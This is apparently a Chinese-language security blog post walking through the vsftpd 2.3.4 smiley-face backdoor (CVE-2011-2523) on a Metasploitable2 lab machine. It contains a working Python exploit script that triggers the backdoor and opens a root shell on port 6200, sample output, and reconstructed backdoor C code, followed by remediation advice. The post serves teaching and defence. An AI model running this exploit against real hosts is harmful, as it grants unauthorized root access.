---
title: 笑脸漏洞：vsftpd 2.3.4 里那个真的后门
date: 2026-11-29
category: 渗透测试
tags: [vsftpd, 后门, CVE-2011-2523, Metasploitable2]
excerpt: 用户名里带一个笑脸就能拿到 root，听起来像段子，但这是 2011 年真实发生过的事。Metasploitable2 里正好留着这个版本，我把检测脚本和拿 shell 的过程都跑了一遍。
---

第一次听说这个漏洞的时候我以为是梗：FTP 用户名里带个 `:)`，服务端就会在 6200 端口给你开一个 root shell。

查了才发现是真的，CVE-2011-2523。2011 年 vsftpd 2.3.4 的源码包被人替换过，里面塞了一段代码，判断用户名里有没有 `:)`，有就在 6200 端口 `exec` 一个 shell。

## 一、靶机环境

Metasploitable2，地址 `192.168.110.129`，上面跑的就是 vsftpd 2.3.4。先看 banner：

```
220 (vsFTPd 2.3.4)
```

版本号直接写在 banner 上，这类「服务主动报版本」的习惯，对防守方来说等于把弱点贴门口。

## 二、检测脚本

```python
import socket, sys, time

HOST = sys.argv[1]

s = socket.create_connection((HOST, 21), timeout=5)
banner = s.recv(1024).decode('utf-8', 'ignore').strip()
print('banner:', banner)
if 'vsftpd 2.3.4' not in banner.lower():
    sys.exit('不是这个版本')

s.sendall(b'USER test:)\r\n')     # 笑脸就在这里
time.sleep(0.5)
s.sendall(b'PASS test\r\n')
time.sleep(2)

shell = socket.create_connection((HOST, 6200), timeout=5)
shell.sendall(b'id\n')
time.sleep(0.6)
print(shell.recv(4096).decode('utf-8', 'ignore'))
```

逻辑只有四步：读 banner 认版本、发带笑脸的用户名、等两秒、连 6200。

## 三、跑出来的结果

```
[1] 连接 192.168.110.129:21
    banner: 220 (vsFTPd 2.3.4)
[2] 发送带笑脸的用户名触发后门
    <- USER test:)  ->  331 Please specify the password.
    <- PASS test    ->  500 OOPS: priv_sock_get_result
[3] 等 2 秒后连 6200（后门端口由 vsftpd 自己开）
[4] 6200 已通，执行命令
    $ uid=0(root) gid=0(root)
    $ root
    $ Linux metasploitable 2.6.24-16-server #1 SMP Thu Apr 10 13:58:00 UTC 2008 i686 GNU/Linux
[+] 完成：这个版本的后门可以把匿名用户直接变成 root
```

三个细节值得记：

**第一，`500 OOPS: priv_sock_get_result` 是正常现象。** 这个报错恰恰说明后门被触发了——父子进程之间那条私有通信管道被 `exec` 出来的 shell 打断了，21 端口的会话就这么废掉，但 6200 已经开好。

**第二，不需要任何凭据。** 用户名随便填，密码随便填，只要用户名里带 `:)`。所以它不是「弱口令」问题，是「服务端本身有鬼」。

**第三，拿到的是 root，不是 ftp 用户。** `uid=0` 直接说明 vsftpd 是以 root 身份跑的，后门继承了这个身份，等于一步登顶。

## 四、成因

官方发布的 vsftpd 2.3.4 tar 包被第三方下载站替换过，解压出来的源码里多了这么一段（还原后的逻辑）：

```c
if (strstr(pass, ":)") || strstr(user, ":)")) {
    /* 后门：在 6200 端口起一个 shell */
    system("/bin/sh -i &");
}
```

对比 2.3.5 的源码，这段是凭空多出来的。所以这个漏洞和配置无关，任何「源码本身被动过」的东西都不在配置检查的射程内。

## 五、怎么修

对使用者来说只有一条：**升级到 2.3.5 以上**，并且从官方站点下载、核对哈希。

```bash
# 官方包带签名，装之前先验
gpg --verify vsftpd-3.0.5.tar.gz.asc vsftpd-3.0.5.tar.gz
```

对防守方，还有几条能兜底的：

| 措施 | 挡住什么 |
| --- | --- |
| 出网/入网只开必要端口 | 6200 这种意外监听直接被防火墙掐掉 |
| vsftpd 用非 root 低权限账号跑 | 后门即使开了也只是普通用户 |
| 定期的端口基线比对 | 21 之外突然多出 6200，一眼能看出异常 |
| 源码/二进制哈希入库 | 包被动过手脚能查出来 |

## 六、这件事真正教给我的

以前我理解的漏洞是「代码写错了」，这个例子是「代码被人改过」。两者的检测手段完全不同：前者靠代码审计，后者靠完整性校验。

所以现在装任何从第三方镜像下来的东西，我都会多看一眼哈希。Metasploitable2 里保留这个版本，就是为了让人亲手试一次——知道一个笑脸能换 root 之后，你对「下载站」这三个字的容忍度会低很多。
